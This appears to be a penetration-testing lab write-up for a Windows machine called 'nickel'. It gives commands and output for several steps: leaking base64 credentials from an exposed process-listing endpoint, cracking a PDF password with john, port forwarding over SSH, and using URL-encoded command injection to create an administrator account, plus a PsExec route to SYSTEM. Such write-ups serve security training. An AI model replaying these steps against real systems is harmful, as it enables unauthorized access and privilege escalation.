## Initial Foothold

Port scan `192.168.195.99`
```
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           FileZilla ftpd 0.9.60 beta
| ftp-syst: 
|_  SYST: UNIX emulated by FileZilla
22/tcp    open  ssh           OpenSSH for_Windows_8.1 (protocol 2.0)
| ssh-hostkey: 
|   3072 86:84:fd:d5:43:27:05:cf:a7:f2:e9:e2:75:70:d5:f3 (RSA)
|   256 9c:93:cf:48:a9:4e:70:f4:60:de:e1:a9:c2:c0:b6:ff (ECDSA)
|_  256 00:4e:d7:3b:0f:9f:e3:74:4d:04:99:0b:b1:8b:de:a5 (ED25519)
135/tcp   open  msrpc?
139/tcp   open  netbios-ssn?
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-03T04:47:31+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=nickel
| Issuer: commonName=nickel
5040/tcp  open  unknown
8089/tcp  open  unknown
33333/tcp open  dgi-serv?
49664/tcp open  unknown
49665/tcp open  unknown
49666/tcp open  unknown
49667/tcp open  unknown
49668/tcp open  unknown
49669/tcp open  unknown

```
Ports
- 21 (ftp) - cannot login anonymously.
- 135 (rpc client) - failed to enumerate anonymously.
```
┌──(kali㉿kali)-[~]
└─$ rpcclient -U "" -N 192.168.195.99 
Cannot connect to server.  Error was NT_STATUS_ACCESS_DENIED
```
- 139, 445 (smb) - access denied.
- 8089 (web) with websites sending us to a different ip `169.254.144.247`. Possibly need proxy.
```
┌──(kali㉿kali)-[~]
└─$ curl --proxy http://192.168.195.99:8089 http://169.254.144.247:33333/list-current-deployments?
Not Found                                                      
```
Didn't get anything there.
- 3389 (rdp) - add `192.168.195.99 nickel` to `/etc/hosts`
```
┌──(kali㉿kali)-[~]
└─$ rdesktop nickel               
Autoselecting keyboard map 'en-us' from locale

ATTENTION! The server uses and invalid security certificate which can not be trusted for
the following identified reasons(s);

 1. Certificate issuer is not trusted by this system.

     Issuer: CN=nickel


Review the following certificate info before you trust it to be added as an exception.
If you do not trust the certificate the connection atempt will be aborted:

    Subject: CN=nickel
     Issuer: CN=nickel
 Valid From: Tue Dec  1 23:34:02 2026
         To: Thu Jun  3 00:34:02 2027

  Certificate fingerprints:

       sha1: 2fc2d872900004fc963b38972154eceeafbfb624
     sha256: fc60c437bf4b941d2155062f03372d0ab83c45b9d866633b2bc6018e439dfb19
```
- 33333 (web) - this webpage shows invalid token. Maybe if we use the paths we found in 8089, we can reach something. We get this from the webpage.
```
Cannot "GET" /list-current-deployments
```

Maybe `GET` is not the right request. What about a `POST` request?
```
┌──(kali㉿kali)-[~]
└─$ curl -v http://192.168.195.99:33333/list-current-deployments --data ""
*   Trying 192.168.195.99:33333...
* Established connection to 192.168.195.99 (192.168.195.99 port 33333) from 192.168.45.205 port 49694 
* using HTTP/1.x
> POST /list-current-deployments HTTP/1.1
> Host: 192.168.195.99:33333
> User-Agent: curl/8.20.0
> Accept: */*
> Content-Length: 0
> Content-Type: application/x-www-form-urlencoded
> 
* Request completely sent off
< HTTP/1.1 200 OK
< Content-Length: 22
< Server: Microsoft-HTTPAPI/2.0
< Date: Thu, 03 Dec 2026 05:38:07 GMT
< 
* Connection #0 to host 192.168.195.99:33333 left intact
<p>Not Implemented</p>                    
```

Try another path
```
┌──(kali㉿kali)-[~]
└─$ curl -v http://192.168.195.99:33333/list-running-procs --data ""
*   Trying 192.168.195.99:33333...
* Established connection to 192.168.195.99 (192.168.195.99 port 33333) from 192.168.45.205 port 40604 
* using HTTP/1.x
...
name        : System Idle Process
commandline : 

name        : System
commandline : 

name        : Registry
commandline : 
...
...
name        : cmd.exe
commandline : cmd.exe C:\windows\system32\DevTasks.exe --deploy C:\work\dev.yaml --user ariah -p "Tm93aXNlU2xvb3BUaGVvcnkxMzkK" --server nickel-dev --protocol ssh

name        : powershell.exe
commandline : powershell.exe -nop -ep bypass C:\windows\system32\ws8089.ps1

name        : powershell.exe
commandline : powershell.exe -nop -ep bypass C:\windows\system32\ws33333.ps1

name        : FileZilla Server.exe
commandline : "C:\Program Files (x86)\FileZilla Server\FileZilla Server.exe"

name        : sshd.exe
commandline : "C:\Program Files\OpenSSH\OpenSSH-Win64\sshd.exe"

name        : VGAuthService.exe
commandline : "C:\Program Files\VMware\VMware Tools\VMware VGAuth\VGAuthService.exe"

name        : vm3dservice.exe
commandline : C:\Windows\system32\vm3dservice.exe

name        : vmtoolsd.exe
commandline : "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"

name        : vm3dservice.exe
commandline : vm3dservice.exe -n

name        : dllhost.exe
commandline : C:\Windows\system32\dllhost.exe /Processid:{02D4B3F1-FD88-11D1-960D-00805FC79235}

name        : WmiPrvSE.exe
commandline : C:\Windows\system32\wbem\wmiprvse.exe

name        : msdtc.exe
commandline : C:\Windows\System32\msdtc.exe
```

We get user ariah -p "Tm93aXNlU2xvb3BUaGVvcnkxMzkK". From cyberchef, using the magic option we find out it is base 64 encoded. Credentials `ariah:NowiseSloopTheory139` obtained

SSH in to ariah and obtain initial foothold.

Alternative:
Can use -X POST instead of --data. --data automatically changes request to POST.
` curl -i http://$IP:33333/list-current-deployments -X POST -H 'Content-Length: 0'`

## Privesc

`whoami /all`
```
User Name    SID
============ =============================================
nickel\ariah S-1-5-21-2696774334-3254175373-101825863-1003


GROUP INFORMATION
-----------------

Group Name                             Type             SID          Attributes
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                   Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State
============================= ==================================== =======
SeShutdownPrivilege           Shut down the system                 Enabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled
SeUndockPrivilege             Remove computer from docking station Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Enabled
SeTimeZonePrivilege           Change the time zone                 Enabled
```

We notice theres a directory named ftp
```
PS C:\> cd ftp 
PS C:\ftp> ls


    Directory: C:\ftp


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         9/1/2020  11:02 AM          46235 Infrastructure.pdf
```

Login from ftp from another terminal to get the file. Otherwise we can set up smb server to transfer it out.
```
┌──(kali㉿kali)-[~]
└─$ ftp ariah@192.168.195.99          
Connected to 192.168.195.99.
220-FileZilla Server 0.9.60 beta
220-written by Tim Kosse (tim.kosse@filezilla-project.org)
220 Please visit https://filezilla-project.org/

331 Password required for ariah
Password: 
230 Logged on
ls
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||52828|)
150 Opening data channel for directory listing of "/"
-r--r--r-- 1 ftp ftp          46235 Sep 01  2020 Infrastructure.pdf
226 Successfully transferred "/"
ftp> mget *
mget Infrastructure.pdf [anpqy?]? yes
229 Entering Extended Passive Mode (|||61984|)
150 Opening data channel for file download from server of "/Infrastructure.pdf"
100% |***************************************************************************************************************| 46235      698.27 KiB/s    00:00 ETA
226 Successfully transferred "/Infrastructure.pdf"
```

We noticed the pdf is locked by a password. We try cracking it with john
```
┌──(kali㉿kali)-[~/offsec/nickel]
└─$ john  -w=/usr/share/wordlists/rockyou.txt pdf.hash 
Using default input encoding: UTF-8
Loaded 1 password hash (PDF [MD5 SHA2 RC4/AES 32/64])
Cost 1 (revision) is 4 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
ariah4168        (Infrastructure.pdf)     
1g 0:00:00:51 DONE (2026-12-03 00:54) 0.01935g/s 193617p/s 193617c/s 193617C/s arial<3..ariadne01
Use the "--show --format=PDF" options to display all of the cracked passwords reliably
Session completed. 
```

In the pdf with password `ariah4168`, we get 
```
Temporary Command endpoint: http://nickel/?
Backup system: http://nickel-backup/backup
NAS: http://corp-nas/files
```

We also notice local port 80 is opened.
```
PS C:\ftp> netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:21             0.0.0.0:0              LISTENING       1900
  TCP    0.0.0.0:22             0.0.0.0:0              LISTENING       1976
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       836
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       1004
  TCP    0.0.0.0:5040           0.0.0.0:0              LISTENING       364
  TCP    0.0.0.0:8089           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:33333          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       620
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       520
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       408
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       1012
  TCP    0.0.0.0:49668          0.0.0.0:0              LISTENING       612
  TCP    0.0.0.0:49669          0.0.0.0:0              LISTENING       1820
  TCP    127.0.0.1:80           0.0.0.0:0              LISTENING       4
  TCP    127.0.0.1:14147        0.0.0.0:0              LISTENING       1900
...
...
```

We port forward to port 80 
```
┌──(kali㉿kali)-[~/offsec/nickel]
└─$ ssh -f -N -L 127.0.0.1:8080:127.0.0.1:80 ariah@192.168.195.99
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
ariah@192.168.195.99's password: NowiseSloopTheory139
```

On the webpage we get this.
```
dev-api started at 2025-12-07T05:47:35 
```

Using what we know about the web server referencing the information in `Infrastructure.pdf` , we know the command injection parameter is at the web root.

```
http://localhost:8080/?whoami
nt authority\system
```

We come up with commands to create a user and add it into administrator and rdp.
```
#To create a user named api with a password of Dork123!  
net user api Dork123! /add  
  
#To add to the administrator and RDP groups  
net localgroup Administrators api /add  
net localgroup 'Remote Desktop Users' api /add
```

Make sure to URL encode them.
```
net%20user%20api%20Dork123!%20%2Fadd  
  
net%20localgroup%20Administrators%20api%20%2Fadd  
  
net%20localgroup%20%27Remote%20Desktop%20Users%27%20api%20%2Fadd
```

Check net users
```
PS C:\ftp> net users

User accounts for \\NICKEL

-------------------------------------------------------------------------------
Administrator            api                      ariah
DefaultAccount           Guest                    WDAGUtilityAccount
The command completed successfully.
```

Alternative: 

Add ariah to administrators group. Relogin ssh
```
Add-LocalGroupMember -Group Administrators -Member ariah
```

Transfer PsExec to ariah and run for privesc to nt authority.
```
scp ./PsExec64.exe ariah@192.168.195.99:C:/Users/ariah/Downloads/psexec.exe
psexec.exe -accepteula -s cmd.exe
```